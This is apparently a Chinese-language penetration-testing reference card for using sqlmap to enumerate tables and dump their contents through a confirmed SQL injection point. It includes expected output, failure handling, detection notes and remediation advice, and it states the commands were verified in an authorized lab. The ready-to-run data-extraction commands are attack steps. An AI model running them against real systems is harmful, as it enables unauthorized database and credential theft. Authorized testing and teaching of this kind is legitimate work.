# sqlmap 数据枚举（R-WEB-27）

- 服务：HTTP Web 应用（已确认的 SQL 注入点） ｜ 端口：HTTP `<PORT>` ｜ 动作：枚举数据库表、导出表内容 ｜ 工具：`sqlmap` ｜ 适用系统与版本：sqlmap 1.10.x（核对 1.10.10#stable，Kali Rolling 2026.3） ｜ 前提：已确认注入点可 UNION 查询（见 [sqlmap基础.md](sqlmap基础.md)） ｜ 占位符：`<TARGET_IP>`、`<PORT>`、`<VALUE>`、`<TABLE>`、`<OUTDIR>` ｜ 证据状态：靶场实测

## 列出表

`sqlmap -u 'http://<TARGET_IP>:<PORT>/search?q=<VALUE>' --batch --tables --output-dir=<OUTDIR> --flush-session </dev/null`
条件：需要枚举当前库的表名时使用。
作用：--tables 枚举表名，--batch 用默认回答，--output-dir 保存日志与导出，--flush-session 忽略旧缓存；SQLite 没有库概念，`--dbs` 会提示只可用 `--tables`。

输出形如 `[INFO] fetching tables for database: ...`、`[N tables]`，随后以表格列出一行一个表名。

## 导出表内容

`sqlmap -u 'http://<TARGET_IP>:<PORT>/search?q=<VALUE>' --batch --dump -T <TABLE> --output-dir=<OUTDIR> --flush-session </dev/null`
条件：已取得表名、需要导出该表全部行时使用。
作用：--dump 先取列再取行，-T 指定表名，导出的 CSV 与日志写入 --output-dir 目录。

输出形如 `Database: ...`、`Table: <TABLE>`、`[N entries]` 的表格，结尾提示 `table ... dumped to CSV file '<OUTDIR>/...'`。

判读：SQLite 下 `Database` 显示 `<current>`；CSV 在 `--output-dir` 指定目录中，写入文档前要脱敏真实凭据。导出结果中的口令为明文，说明应用没有口令哈希存储——这是修复建议的一部分。

## 预期输出与失败分支

- `--dbs` 报 `on SQLite it is not possible to enumerate databases (use only '--tables')`：改用 `--tables`。
- `--dump` 报列类型未知或大量 500：目标有过滤或注入点不稳定，检查响应变化后再用 `--technique` 限定。
- 表名猜不到：先 `--tables`，再考虑 `--dump-all`（请求多、易被发现）。

## 对应检测观测

- `--dump` 会产生大量按字符/按行请求；访问日志中出现密集的参数化请求序列。

## 来源与许可

- 项目自行补写，MIT 许可；命令在 sqlmap 1.10.10#stable（Kali Rolling 2026.3）与授权靶场核对；SQLite 注入机制见 [SQL注入与参数绑定](../SQL注入与参数绑定/README.md)；sqlmap 为 GPL-2.0 许可。
